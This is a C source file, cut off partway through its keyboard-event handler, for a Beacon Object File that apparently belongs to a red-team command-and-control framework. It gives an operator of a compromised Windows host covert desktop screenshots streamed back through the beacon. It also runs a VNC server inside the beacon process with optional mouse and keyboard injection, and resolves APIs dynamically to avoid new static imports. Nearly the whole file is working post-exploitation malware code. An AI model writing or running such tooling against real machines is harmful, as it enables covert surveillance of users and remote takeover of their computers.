/*
 * bof/desktop_vnc/desktop_vnc.c
 *
 * Desktop collection BOF for the Windows beacon (COFF, loaded by
 * COFFLoader3). Two capabilities over one entrypoint, both read-only
 * by default so the operator watches the desktop without touching it:
 *
 *   snap [scale]        one GDI screen capture, downscaled to 8-bit
 *                       grayscale, RLE compressed and base64 streamed
 *                       back through BeaconOutput (MITRE T1113).
 *   serve [port] [mode] background RFB 3.8 view-only VNC server thread
 *                       inside the beacon process; any VNC client can
 *                       watch the live desktop (MITRE T1021.005).
 *                       mode = view (default) or full (mouse + keyboard
 *                       injection, a documented lab capability).
 *   stop                signal the serve thread (named event) to exit.
 *
 * Every API resolves either through the beacon IAT (__imp_ symbols kept
 * by COFFLoader3.c g_symbol_table) or dynamically through
 * LoadLibraryA/GetProcAddress, so the object adds no new static imports
 * and never links the CRT.
 *
 * Build: x86_64-w64-mingw32-gcc -c -fPIC -O2 -fno-stack-protector
 *        desktop_vnc.c -o desktop_vnc.x64.o
 *
 * SPDX-License-Identifier: LicenseRef-AGPL-NOAI-1.0
 * Licensed under the AGPLv3 + NOAI terms (LICENSE: AGPL-NOAI-1.0).
 */

#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <windows.h>

#define CALLBACK_OUTPUT 0x0
#define CALLBACK_ERROR 0x0D

#define DVNC_MAX_B64 (190 * 1024)
#define DVNC_CHUNK (2048)
#define DVNC_DEFAULT_PORT 5900
#define DVNC_DEFAULT_SCALE 50
#define DVNC_POLL_MS 200
#define FIONBIO_IOCTL 0x8004667B

extern void BeaconOutput(int type, const char *data, int len);
extern void BeaconPrintf(int type, const char *fmt, ...);
extern unsigned int BofPinSections(void);
extern void BofUnpinSections(unsigned int id);
extern void BofFreeSectionsAndExitThread(unsigned int id, unsigned int code);

extern void *__imp_WSAStartup;
extern void *__imp_WSASocketA;
extern void *__imp_bind;
extern void *__imp_listen;
extern void *__imp_accept;
extern void *__imp_send;
extern void *__imp_recv;
extern void *__imp_closesocket;
extern void *__imp_htons;
extern void *__imp_htonl;
extern void *__imp_select;
extern void *__imp_ioctlsocket;
extern void *__imp_LoadLibraryA;
extern void *__imp_GetModuleHandleA;
extern void *__imp_GetProcAddress;
extern void *__imp_VirtualAlloc;
extern void *__imp_VirtualFree;
extern void *__imp_CreateThread;
extern void *__imp_Sleep;
extern void *__imp_CloseHandle;
extern void *__imp_GetTickCount64;
extern void *__imp_GetCurrentProcessId;

typedef int (WINAPI *wsastartup_t)(WORD, void *);
typedef SOCKET (WINAPI *wsasocket_t)(int, int, int, void *, unsigned int, DWORD);
typedef int (WINAPI *bind_t)(SOCKET, const struct sockaddr *, int);
typedef int (WINAPI *listen_t)(SOCKET, int);
typedef SOCKET (WINAPI *accept_t)(SOCKET, struct sockaddr *, int *);
typedef int (WINAPI *send_t)(SOCKET, const char *, int, int);
typedef int (WINAPI *recv_t)(SOCKET, char *, int, int);
typedef int (WINAPI *closesocket_t)(SOCKET);
typedef unsigned short (WINAPI *htons_t)(unsigned short);
typedef unsigned long (WINAPI *htonl_t)(unsigned long);
typedef int (WINAPI *ioctlsocket_t)(SOCKET, long, unsigned long *);
typedef int (WINAPI *select_t)(int, void *, void *, void *, const struct timeval *);
typedef HDC (WINAPI *getdc_t)(HWND);
typedef int (WINAPI *releasedc_t)(HWND, HDC);
typedef HDC (WINAPI *createcompatdc_t)(HDC);
typedef HBITMAP (WINAPI *createcompatbitmap_t)(HDC, int, int);
typedef BOOL (WINAPI *deletedc_t)(HDC);
typedef BOOL (WINAPI *deleteobject_t)(HANDLE);
typedef HANDLE (WINAPI *selectobject_t)(HDC, HANDLE);
typedef BOOL (WINAPI *bitblt_t)(HDC, int, int, int, int, HDC, int, int, DWORD);
typedef int (WINAPI *getdibits_t)(HDC, HBITMAP, unsigned int, unsigned int, void *, void *, unsigned int);
typedef int (WINAPI *getsystemmetrics_t)(int);
typedef void (WINAPI *mouse_event_t)(DWORD, DWORD, DWORD, DWORD, ULONG_PTR);
typedef void (WINAPI *keybd_event_t)(BYTE, BYTE, DWORD, ULONG_PTR);
typedef BOOL (WINAPI *set_cursor_pos_t)(int, int);
typedef short (WINAPI *vk_key_scan_t)(char);
typedef int (WINAPI *setsockopt_t)(SOCKET, int, int, const char *, int);
typedef DWORD (WINAPI *wait_for_object_t)(HANDLE, DWORD);
typedef HANDLE (WINAPI *create_event_t)(void *, int, int, const char *);
typedef HANDLE (WINAPI *open_event_t)(DWORD, int, const char *);
typedef BOOL (WINAPI *set_event_t)(HANDLE);
typedef unsigned long long (WINAPI *tick_t)(void);
typedef HANDLE (WINAPI *make_thread_t)(void *, SIZE_T, void *, void *, DWORD, DWORD *);

typedef struct
{
    void *get_dc;
    void *release_dc;
    void *create_compat_dc;
    void *create_compat_bitmap;
    void *delete_dc;
    void *delete_object;
    void *select_object;
    void *bit_blt;
    void *get_dibits;
    void *get_system_metrics;
    void *mouse_event;
    void *keybd_event;
    void *set_cursor_pos;
    void *vk_key_scan;
    void *setsockopt;
    void *wait_for_single_object;
    void *create_event;
    void *open_event;
    void *set_event;
} api_t;

typedef struct
{
    SOCKET listener;
    int port;
    int full_control;
    api_t api;
    int screen_w;
    int screen_h;
    int frame_w;
    int frame_h;
    int frame_bytes;
    unsigned short *frame;
    unsigned short *previous;
    char password[16];
    char event_name[64];
    unsigned int pin_id;
} vnc_ctx_t;

static void *heap_get(SIZE_T size)
{
    return ((void *(WINAPI *)(void *, SIZE_T, DWORD, DWORD))__imp_VirtualAlloc)(
        NULL, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
}

static void heap_drop(void *ptr)
{
    if (ptr)
        ((BOOL (WINAPI *)(void *, SIZE_T, DWORD))__imp_VirtualFree)(ptr, 0, MEM_RELEASE);
}

static void memzero(void *dst, SIZE_T len)
{
    unsigned char *cursor = (unsigned char *)dst;
    while (len--)
        *cursor++ = 0;
}

static void close_handle(HANDLE handle)
{
    if (handle)
        ((void (WINAPI *)(HANDLE))__imp_CloseHandle)(handle);
}

static int rows_differ(const unsigned short *a, const unsigned short *b, int words)
{
    for (int i = 0; i < words; i++)
    {
        if (a[i] != b[i])
            return 1;
    }
    return 0;
}

static void *load_module(const char *name)
{
    return (void *)((HMODULE(WINAPI *)(LPCSTR))__imp_LoadLibraryA)(name);
}

static void *proc_addr(void *module, const char *name)
{
    if (!module)
        return NULL;
    return (void *)((FARPROC(WINAPI *)(HMODULE, LPCSTR))__imp_GetProcAddress)((HMODULE)module, name);
}

static void fill_api(api_t *api)
{
    void *gdi = load_module("gdi32.dll");
    void *user = load_module("user32.dll");
    void *ws2 = load_module("ws2_32.dll");
    void *kernel = (void *)((HMODULE(WINAPI *)(LPCSTR))__imp_GetModuleHandleA)("kernel32.dll");
    api->get_dc = proc_addr(user, "GetDC");
    api->release_dc = proc_addr(user, "ReleaseDC");
    api->create_compat_dc = proc_addr(gdi, "CreateCompatibleDC");
    api->create_compat_bitmap = proc_addr(gdi, "CreateCompatibleBitmap");
    api->delete_dc = proc_addr(gdi, "DeleteDC");
    api->delete_object = proc_addr(gdi, "DeleteObject");
    api->select_object = proc_addr(gdi, "SelectObject");
    api->bit_blt = proc_addr(gdi, "BitBlt");
    api->get_dibits = proc_addr(gdi, "GetDIBits");
    api->get_system_metrics = proc_addr(user, "GetSystemMetrics");
    api->mouse_event = proc_addr(user, "mouse_event");
    api->keybd_event = proc_addr(user, "keybd_event");
    api->set_cursor_pos = proc_addr(user, "SetCursorPos");
    api->vk_key_scan = proc_addr(user, "VkKeyScanA");
    api->setsockopt = proc_addr(ws2, "setsockopt");
    api->wait_for_single_object = proc_addr(kernel, "WaitForSingleObject");
    api->create_event = proc_addr(kernel, "CreateEventA");
    api->open_event = proc_addr(kernel, "OpenEventA");
    api->set_event = proc_addr(kernel, "SetEvent");
}

static void b64_encode(const unsigned char *src, int len, char *dst, int *out_len)
{
    static const char table[] =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    int i = 0;
    int written = 0;
    while (i + 2 < len && written + 4 < DVNC_MAX_B64)
    {
        unsigned int triple = ((unsigned int)src[i] << 16) |
                              ((unsigned int)src[i + 1] << 8) | (unsigned int)src[i + 2];
        dst[written++] = table[(triple >> 18) & 0x3F];
        dst[written++] = table[(triple >> 12) & 0x3F];
        dst[written++] = table[(triple >> 6) & 0x3F];
        dst[written++] = table[triple & 0x3F];
        i += 3;
    }
    if (i < len && written + 4 < DVNC_MAX_B64)
    {
        unsigned int triple = (unsigned int)src[i] << 16;
        int rem = len - i;
        if (rem == 2)
            triple |= (unsigned int)src[i + 1] << 8;
        dst[written++] = table[(triple >> 18) & 0x3F];
        dst[written++] = table[(triple >> 12) & 0x3F];
        dst[written++] = (rem == 2) ? table[(triple >> 6) & 0x3F] : '=';
        dst[written++] = '=';
    }
    dst[written] = '\0';
    *out_len = written;
}

static void emit_b64(const unsigned char *data, int len, const char *header)
{
    char *encoded = (char *)heap_get(DVNC_MAX_B64 + 16);
    char *chunk = (char *)heap_get(DVNC_CHUNK + 16);
    int encoded_len = 0;
    int sent = 0;
    if (!encoded || !chunk)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] heap failed for payload encode\n");
        heap_drop(encoded);
        heap_drop(chunk);
        return;
    }
    b64_encode(data, len, encoded, &encoded_len);
    BeaconPrintf(CALLBACK_OUTPUT, "%s b64=%d\n", header, encoded_len);
    while (sent < encoded_len)
    {
        int take = DVNC_CHUNK;
        if (sent + take > encoded_len)
            take = encoded_len - sent;
        for (int i = 0; i < take; i++)
            chunk[i] = encoded[sent + i];
        chunk[take] = '\0';
        BeaconOutput(CALLBACK_OUTPUT, chunk, take);
        sent += take;
    }
    BeaconOutput(CALLBACK_OUTPUT, "\n", 1);
    heap_drop(encoded);
    heap_drop(chunk);
}

static int rle_gray(unsigned char *dst, int dst_max, const unsigned char *gray, int count)
{
    int written = 0;
    int i = 0;
    while (i < count && written + 1 < dst_max)
    {
        unsigned char value = gray[i];
        int run = 1;
        while (i + run < count && gray[i + run] == value && run < 255)
            run++;
        dst[written++] = (unsigned char)run;
        dst[written++] = value;
        i += run;
    }
    return written;
}

static void append_str(char **cursor, const char *text)
{
    while (*text)
        *(*cursor)++ = *text++;
}

static void append_int(char **cursor, int value)
{
    char digits[12];
    int index = 0;
    if (value < 0)
    {
        *(*cursor)++ = '-';
        value = -value;
    }
    do
    {
        digits[index++] = (char)('0' + (value % 10));
        value /= 10;
    } while (value);
    while (index--)
        *(*cursor)++ = digits[index];
}

static void parse_tokens(const char *args, char tokens[8][32], int *token_count)
{
    int index = 0;
    int pos = 0;
    *token_count = 0;
    while (args && args[index] && *token_count < 8)
    {
        while (args[index] == ' ' || args[index] == ',' || args[index] == '\t')
            index++;
        if (!args[index])
            break;
        pos = 0;
        while (args[index] && args[index] != ' ' && args[index] != ',' && args[index] != '\t' && pos < 31)
            tokens[*token_count][pos++] = args[index++];
        tokens[*token_count][pos] = '\0';
        (*token_count)++;
    }
}

static int token_int(const char *token, int fallback)
{
    int value = 0;
    int digits = 0;
    if (!token)
        return fallback;
    while (*token)
    {
        if (*token < '0' || *token > '9')
            return fallback;
        value = value * 10 + (*token - '0');
        digits++;
        token++;
    }
    return digits ? value : fallback;
}

static void go_snap(const char *args)
{
    char tokens[8][32];
    int token_count = 0;
    int scale = DVNC_DEFAULT_SCALE;
    api_t api;
    HDC screen_dc = NULL;
    HDC mem_dc = NULL;
    HBITMAP bmp = NULL;
    HANDLE prev_bmp = NULL;
    int screen_w = 0;
    int screen_h = 0;
    int out_w = 0;
    int out_h = 0;
    unsigned char *raw = NULL;
    unsigned char *gray = NULL;
    unsigned char *rle = NULL;
    BITMAPINFO bmi;
    int raw_size = 0;
    int gray_size = 0;
    int rle_len = 0;

    parse_tokens(args, tokens, &token_count);
    if (token_count > 1)
        scale = token_int(tokens[1], DVNC_DEFAULT_SCALE);
    if (scale < 5)
        scale = 5;
    if (scale > 100)
        scale = 100;

    fill_api(&api);
    if (!api.get_dc || !api.create_compat_dc || !api.create_compat_bitmap ||
        !api.select_object || !api.bit_blt || !api.get_dibits || !api.get_system_metrics)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] gdi32/user32 not resolvable\n");
        return;
    }

    screen_w = ((getsystemmetrics_t)api.get_system_metrics)(0);
    screen_h = ((getsystemmetrics_t)api.get_system_metrics)(1);
    if (screen_w <= 0 || screen_h <= 0)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] no desktop metrics (session without a desktop?)\n");
        return;
    }
    out_w = screen_w * scale / 100;
    out_h = screen_h * scale / 100;
    if (out_w < 1)
        out_w = 1;
    if (out_h < 1)
        out_h = 1;
    raw_size = screen_w * screen_h * 4;
    gray_size = out_w * out_h;
    raw = (unsigned char *)heap_get((SIZE_T)raw_size);
    gray = (unsigned char *)heap_get((SIZE_T)gray_size);
    rle = (unsigned char *)heap_get((SIZE_T)gray_size * 2 + 16);
    if (!raw || !gray || !rle)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] heap failed (%d bytes)\n", raw_size);
        heap_drop(raw);
        heap_drop(gray);
        heap_drop(rle);
        return;
    }

    screen_dc = ((getdc_t)api.get_dc)(NULL);
    if (!screen_dc)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] GetDC failed\n");
        goto snap_done;
    }
    mem_dc = ((createcompatdc_t)api.create_compat_dc)(screen_dc);
    bmp = ((createcompatbitmap_t)api.create_compat_bitmap)(screen_dc, screen_w, screen_h);
    if (!mem_dc || !bmp)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] compatible DC/bitmap failed\n");
        goto snap_done;
    }
    prev_bmp = ((selectobject_t)api.select_object)(mem_dc, bmp);
    if (!((bitblt_t)api.bit_blt)(mem_dc, 0, 0, screen_w, screen_h, screen_dc, 0, 0, SRCCOPY | CAPTUREBLT))
    {
        if (!((bitblt_t)api.bit_blt)(mem_dc, 0, 0, screen_w, screen_h, screen_dc, 0, 0, SRCCOPY))
        {
            BeaconPrintf(CALLBACK_ERROR, "[dvnc] BitBlt failed\n");
            goto snap_done;
        }
    }

    memzero(&bmi, sizeof(bmi));
    bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = screen_w;
    bmi.bmiHeader.biHeight = -screen_h;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biCompression = BI_RGB;
    if (((getdibits_t)api.get_dibits)(mem_dc, bmp, 0, (unsigned int)screen_h, raw, &bmi, DIB_RGB_COLORS) <= 0)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] GetDIBits failed\n");
        goto snap_done;
    }

    for (int y = 0; y < out_h; y++)
    {
        int src_y = (y * screen_h) / out_h;
        for (int x = 0; x < out_w; x++)
        {
            int src_x = (x * screen_w) / out_w;
            const unsigned char *pixel = raw + ((SIZE_T)src_y * screen_w + src_x) * 4;
            int lum = (pixel[2] * 299 + pixel[1] * 587 + pixel[0] * 114) / 1000;
            if (lum < 0)
                lum = 0;
            if (lum > 255)
                lum = 255;
            gray[(SIZE_T)y * out_w + x] = (unsigned char)lum;
        }
    }

    rle_len = rle_gray(rle, gray_size * 2, gray, gray_size);
    {
        char header[96];
        char *cursor = header;
        append_str(&cursor, "LZDESKTOP1 size=");
        append_int(&cursor, out_w);
        append_str(&cursor, "x");
        append_int(&cursor, out_h);
        append_str(&cursor, " scale=");
        append_int(&cursor, scale);
        append_str(&cursor, " fmt=gray-rle");
        *cursor = '\0';
        emit_b64(rle, rle_len, header);
        BeaconPrintf(CALLBACK_OUTPUT, "[dvnc] snap %dx%d -> %dx%d (rle %d bytes)\n",
                     screen_w, screen_h, out_w, out_h, rle_len);
    }

snap_done:
    if (prev_bmp && mem_dc)
        ((selectobject_t)api.select_object)(mem_dc, prev_bmp);
    if (bmp)
        ((deleteobject_t)api.delete_object)(bmp);
    if (mem_dc)
        ((deletedc_t)api.delete_dc)(mem_dc);
    if (screen_dc)
        ((releasedc_t)api.release_dc)(NULL, screen_dc);
    heap_drop(rle);
    heap_drop(gray);
    heap_drop(raw);
}

static void rgb565_capture(vnc_ctx_t *ctx)
{
    HDC screen_dc = NULL;
    HDC mem_dc = NULL;
    HBITMAP bmp = NULL;
    HANDLE prev_bmp = NULL;
    unsigned char *raw = NULL;
    BITMAPINFO bmi;

    screen_dc = ((getdc_t)ctx->api.get_dc)(NULL);
    if (!screen_dc)
        return;
    mem_dc = ((createcompatdc_t)ctx->api.create_compat_dc)(screen_dc);
    bmp = ((createcompatbitmap_t)ctx->api.create_compat_bitmap)(screen_dc, ctx->screen_w, ctx->screen_h);
    if (!mem_dc || !bmp)
    {
        if (bmp)
            ((deleteobject_t)ctx->api.delete_object)(bmp);
        if (mem_dc)
            ((deletedc_t)ctx->api.delete_dc)(mem_dc);
        ((releasedc_t)ctx->api.release_dc)(NULL, screen_dc);
        return;
    }
    prev_bmp = ((selectobject_t)ctx->api.select_object)(mem_dc, bmp);
    ((bitblt_t)ctx->api.bit_blt)(mem_dc, 0, 0, ctx->screen_w, ctx->screen_h, screen_dc, 0, 0, SRCCOPY | CAPTUREBLT);

    memzero(&bmi, sizeof(bmi));
    bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = ctx->screen_w;
    bmi.bmiHeader.biHeight = -ctx->screen_h;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biCompression = BI_RGB;
    raw = (unsigned char *)heap_get((SIZE_T)ctx->screen_w * ctx->screen_h * 4);
    if (raw && ((getdibits_t)ctx->api.get_dibits)(mem_dc, bmp, 0, (unsigned int)ctx->screen_h, raw, &bmi, DIB_RGB_COLORS) > 0)
    {
        for (int y = 0; y < ctx->frame_h; y++)
        {
            int src_y = (y * ctx->screen_h) / ctx->frame_h;
            for (int x = 0; x < ctx->frame_w; x++)
            {
                int src_x = (x * ctx->screen_w) / ctx->frame_w;
                const unsigned char *pixel = raw + ((SIZE_T)src_y * ctx->screen_w + src_x) * 4;
                unsigned short r5 = (unsigned short)((pixel[2] >> 3) & 0x1F);
                unsigned short g6 = (unsigned short)((pixel[1] >> 2) & 0x3F);
                unsigned short b5 = (unsigned short)((pixel[0] >> 3) & 0x1F);
                ctx->frame[(SIZE_T)y * ctx->frame_w + x] = (unsigned short)((r5 << 11) | (g6 << 5) | b5);
            }
        }
    }
    heap_drop(raw);
    ((selectobject_t)ctx->api.select_object)(mem_dc, prev_bmp);
    ((deleteobject_t)ctx->api.delete_object)(bmp);
    ((deletedc_t)ctx->api.delete_dc)(mem_dc);
    ((releasedc_t)ctx->api.release_dc)(NULL, screen_dc);
}

static int sock_send_all(SOCKET sock, const char *data, int len)
{
    int sent = 0;
    while (sent < len)
    {
        int take = ((send_t)__imp_send)(sock, data + sent, len - sent, 0);
        if (take <= 0)
            return 0;
        sent += take;
    }
    return 1;
}

static int sock_recv_fill(SOCKET sock, char *buffer, int len)
{
    int got = 0;
    while (got < len)
    {
        int take = ((recv_t)__imp_recv)(sock, buffer + got, len - got, 0);
        if (take <= 0)
            return 0;
        got += take;
    }
    return 1;
}

static void put_u16(char *dst, int value)
{
    dst[0] = (char)((value >> 8) & 0xFF);
    dst[1] = (char)(value & 0xFF);
}

static void put_u32(char *dst, int value)
{
    dst[0] = (char)((value >> 24) & 0xFF);
    dst[1] = (char)((value >> 16) & 0xFF);
    dst[2] = (char)((value >> 8) & 0xFF);
    dst[3] = (char)(value & 0xFF);
}

static unsigned char bitrev8(unsigned char b)
{
    b = (unsigned char)(((b & 0xF0) >> 4) | ((b & 0x0F) << 4));
    b = (unsigned char)(((b & 0xCC) >> 2) | ((b & 0x33) << 2));
    b = (unsigned char)(((b & 0xAA) >> 1) | ((b & 0x55) << 1));
    return b;
}

static void make_event_name(char *out, int cap)
{
    DWORD pid = ((DWORD (WINAPI *)(void))__imp_GetCurrentProcessId)();
    const char *prefix = "Local\\LzDvnc";
    int n = 0;
    while (prefix[n] && n < cap - 1) { out[n] = prefix[n]; n++; }
    char hex[9];
    int h = 0;
    do { DWORD d = pid & 0xF; hex[h++] = (char)(d < 10 ? '0' + d : 'a' + (d - 10)); pid >>= 4; } while (pid && h < 8);
    while (h > 0 && n < cap - 1) out[n++] = hex[--h];
    const char *suffix = "Stop";
    for (int i = 0; suffix[i] && n < cap - 1; i++) out[n++] = suffix[i];
    out[n] = 0;
}

static int vnc_des_encrypt(const char *password, const unsigned char challenge[16], unsigned char out[16])
{
    void *bcrypt = load_module("bcrypt.dll");
    if (!bcrypt) return 0;
    typedef LONG (WINAPI *pBCryptOpenAlgorithmProvider)(void **, const wchar_t *, const wchar_t *, DWORD, DWORD);
    typedef LONG (WINAPI *pBCryptSetProperty)(void *, const wchar_t *, unsigned char *, DWORD, DWORD);
    typedef LONG (WINAPI *pBCryptGenerateSymmetricKey)(void *, void **, unsigned char *, DWORD, unsigned char *, DWORD, DWORD);
    typedef LONG (WINAPI *pBCryptEncrypt)(void *, unsigned char *, DWORD, void *, unsigned char *, DWORD, unsigned char *, DWORD, DWORD *, DWORD);
    typedef LONG (WINAPI *pBCryptDestroyKey)(void *);
    typedef LONG (WINAPI *pBCryptCloseAlgorithmProvider)(void *, DWORD);

    pBCryptOpenAlgorithmProvider open_prov = (pBCryptOpenAlgorithmProvider)proc_addr(bcrypt, "BCryptOpenAlgorithmProvider");
    pBCryptSetProperty set_prop = (pBCryptSetProperty)proc_addr(bcrypt, "BCryptSetProperty");
    pBCryptGenerateSymmetricKey gen_key = (pBCryptGenerateSymmetricKey)proc_addr(bcrypt, "BCryptGenerateSymmetricKey");
    pBCryptEncrypt encrypt = (pBCryptEncrypt)proc_addr(bcrypt, "BCryptEncrypt");
    pBCryptDestroyKey destroy_key = (pBCryptDestroyKey)proc_addr(bcrypt, "BCryptDestroyKey");
    pBCryptCloseAlgorithmProvider close_prov = (pBCryptCloseAlgorithmProvider)proc_addr(bcrypt, "BCryptCloseAlgorithmProvider");
    if (!open_prov || !set_prop || !gen_key || !encrypt || !destroy_key || !close_prov)
        return 0;

    void *hAlg = NULL;
    void *hKey = NULL;
    if (open_prov(&hAlg, L"DES", NULL, 0, 0) != 0) return 0;
    if (set_prop(hAlg, L"ChainingMode", (unsigned char *)L"ChainingModeECB", sizeof(L"ChainingModeECB"), 0) != 0)
    {
        close_prov(hAlg, 0);
        return 0;
    }
    unsigned char key[8];
    for (int i = 0; i < 8; i++)
        key[i] = bitrev8((unsigned char)(password && password[i] ? password[i] : 0));
    if (gen_key(hAlg, &hKey, NULL, 0, key, 8, 0) != 0)
    {
        close_prov(hAlg, 0);
        return 0;
    }
    unsigned char tmp[16];
    DWORD outlen = 0;
    LONG st = encrypt(hKey, (unsigned char *)challenge, 16, NULL, NULL, 0, tmp, 16, &outlen, 0);
    destroy_key(hKey);
    close_prov(hAlg, 0);
    if (st != 0 || outlen != 16) return 0;
    for (int i = 0; i < 16; i++) out[i] = tmp[i];
    return 1;
}

static void random_challenge(unsigned char out[16])
{
    void *adv = load_module("advapi32.dll");
    typedef unsigned char (WINAPI *pSystemFunction036)(void *, unsigned long);
    pSystemFunction036 rnd = (pSystemFunction036)proc_addr(adv, "SystemFunction036");
    if (rnd && rnd(out, 16)) return;
    unsigned long long v = ((unsigned long long (WINAPI *)(void))__imp_GetTickCount64)();
    v ^= ((unsigned long long)((DWORD (WINAPI *)(void))__imp_GetCurrentProcessId)()) << 32;
    for (int i = 0; i < 16; i++)
    {
        v = v * 6364136223846793005ULL + 1442695040888963407ULL;
        out[i] = (unsigned char)(v >> 33);
    }
}

static void gen_password(char out[9])
{
    unsigned long long v = ((unsigned long long (WINAPI *)(void))__imp_GetTickCount64)();
    v ^= ((unsigned long long)((DWORD (WINAPI *)(void))__imp_GetCurrentProcessId)()) << 21;
    const char *alphabet = "abcdefghijkmnpqrstuvwxyz23456789";
    for (int i = 0; i < 8; i++)
    {
        v = v * 6364136223846793005ULL + 1442695040888963407ULL;
        out[i] = alphabet[(v >> 33) & 31];
    }
    out[8] = 0;
}

static int rfb_handshake(SOCKET client, vnc_ctx_t *ctx)
{
    char buffer[32];
    char name[] = "LazyOwn desktop";
    int name_len = 15;
    unsigned char challenge[16];
    unsigned char response[16];
    unsigned char expected[16];

    if (!sock_send_all(client, "RFB 003.008\\n", 12))
        return 0;
    if (!sock_recv_fill(client, buffer, 12))
        return 0;
    if (buffer[0] != 'R' || buffer[1] != 'F' || buffer[2] != 'B')
        return 0;
    // Security types: exactly one, VNC Authentication (2)
    buffer[0] = 0x01;
    buffer[1] = 0x02;
    if (!sock_send_all(client, buffer, 2))
        return 0;
    if (!sock_recv_fill(client, buffer, 1))
        return 0;
    if ((unsigned char)buffer[0] != 0x02)
        return 0;

    random_challenge(challenge);
    if (!sock_send_all(client, (const char *)challenge, 16))
        return 0;
    if (!sock_recv_fill(client, (char *)response, 16))
        return 0;
    if (!vnc_des_encrypt(ctx->password, challenge, expected))
    {
        put_u32(buffer, 1);
        sock_send_all(client, buffer, 4);
        return 0;
    }
    int ok = 1;
    for (int i = 0; i < 16; i++)
        if (response[i] != expected[i]) ok = 0;
    if (!ok)
    {
        put_u32(buffer, 1);
        sock_send_all(client, buffer, 4);
        put_u32(buffer, 0);
        sock_send_all(client, buffer, 4);
        return 0;
    }
    memzero(buffer, 4);
    if (!sock_send_all(client, buffer, 4))
        return 0;
    if (!sock_recv_fill(client, buffer, 1))
        return 0;
    put_u16(buffer, ctx->frame_w);
    put_u16(buffer + 2, ctx->frame_h);
    buffer[4] = 16;
    buffer[5] = 16;
    buffer[6] = 0;
    buffer[7] = 1;
    put_u16(buffer + 8, 31);
    put_u16(buffer + 10, 63);
    put_u16(buffer + 12, 31);
    buffer[14] = 11;
    buffer[15] = 5;
    buffer[16] = 0;
    buffer[17] = 0;
    buffer[18] = 0;
    buffer[19] = 0;
    if (!sock_send_all(client, buffer, 20))
        return 0;
    put_u32(buffer, name_len);
    if (!sock_send_all(client, buffer, 4))
        return 0;
    return sock_send_all(client, name, name_len);
}

static void send_framebuffer_update(SOCKET client, vnc_ctx_t *ctx, int incremental)
{
    char *packet = NULL;
    int header_len = 16;
    int row_bytes = ctx->frame_w * 2;
    int first_row = 0;
    int last_row = ctx->frame_h - 1;
    int rows = 0;
    int changed = 0;

    rgb565_capture(ctx);

    if (incremental && ctx->previous)
    {
        first_row = ctx->frame_h;
        last_row = -1;
        for (int y = 0; y < ctx->frame_h; y++)
        {
            if (rows_differ(ctx->frame + (SIZE_T)y * ctx->frame_w,
                            ctx->previous + (SIZE_T)y * ctx->frame_w,
                            ctx->frame_w))
            {
                changed = 1;
                if (y < first_row)
                    first_row = y;
                last_row = y;
            }
        }
        if (!changed)
            return;
    }
    else
    {
        changed = 1;
    }
    if (first_row > last_row)
    {
        first_row = 0;
        last_row = ctx->frame_h - 1;
    }
    rows = last_row - first_row + 1;

    packet = (char *)heap_get((SIZE_T)header_len + (SIZE_T)rows * row_bytes);
    if (!packet)
        return;
    packet[0] = 0x00;
    packet[1] = 0x00;
    put_u16(packet + 2, 1);
    put_u16(packet + 4, 0);
    put_u16(packet + 6, first_row);
    put_u16(packet + 8, ctx->frame_w);
    put_u16(packet + 10, rows);
    put_u32(packet + 12, 0);
    for (int y = 0; y < rows; y++)
        memcpy(packet + header_len + (SIZE_T)y * row_bytes,
               ctx->frame + (SIZE_T)(first_row + y) * ctx->frame_w,
               (SIZE_T)row_bytes);
    sock_send_all(client, packet, header_len + rows * row_bytes);
    heap_drop(packet);
    for (int i = 0; i < ctx->frame_bytes / 2; i++)
        ctx->previous[i] = ctx->frame[i];
}

static void rfb_pointer_event(vnc_ctx_t *ctx, const char *msg, unsigned char *prev_mask)
{
    int mask = (unsigned char)msg[1];
    int x = (((unsigned char)msg[2]) << 8) | (unsigned char)msg[3];
    int y = (((unsigned char)msg[4]) << 8) | (unsigned char)msg[5];
    mouse_event_t mouse = (mouse_event_t)ctx->api.mouse_event;
    static const DWORD down_flags[3] = {MOUSEEVENTF_LEFTDOWN, MOUSEEVENTF_MIDDLEDOWN, MOUSEEVENTF_RIGHTDOWN};
    static const DWORD up_flags[3] = {MOUSEEVENTF_LEFTUP, MOUSEEVENTF_MIDDLEUP, MOUSEEVENTF_RIGHTUP};
    static const int bits[3] = {0x01, 0x04, 0x02};

    if (!mouse)
        return;
    if (x >= ctx->frame_w)
        x = ctx->frame_w - 1;
    if (y >= ctx->frame_h)
        y = ctx->frame_h - 1;
    ((set_cursor_pos_t)ctx->api.set_cursor_pos)(x * ctx->screen_w / ctx->frame_w,
                                                y * ctx->screen_h / ctx->frame_h);
    for (int button = 0; button < 3; button++)
    {
        if ((mask & bits[button]) && !(*prev_mask & bits[button]))
            ((mouse_event_t)mouse)(down_flags[button], 0, 0, 0, 0);
        else if (!(mask & bits[button]) && (*prev_mask & bits[button]))
            ((mouse_event_t)mouse)(up_flags[button], 0, 0, 0, 0);
    }
    if ((mask & 0x08) && !(*prev_mask & 0x08))
        ((mouse_event_t)mouse)(MOUSEEVENTF_WHEEL, 0, 0, (DWORD)(int)(signed char)msg[5], 0);
    *prev_mask = (unsigned char)mask;
}

static void rfb_key_event(vnc_ctx_t *ctx, const char *msg)
{
    unsigned int keysym = ((unsigned int)(unsigned char)msg[4] << 24) |
                          ((unsigned int)(unsigned char)msg[5] << 16) |
                          ((unsigned int)(unsigned char)msg[6] << 8) |
                          (unsigned int)(unsigned char)msg[7];
    int down = msg[1] ? 1 : 0;
    DWORD vk = 0;
    int shifted = 0;
    keybd_event_t key = (keybd_event_t)ctx->api.keybd_event;

    if (!key || !down)
        return;
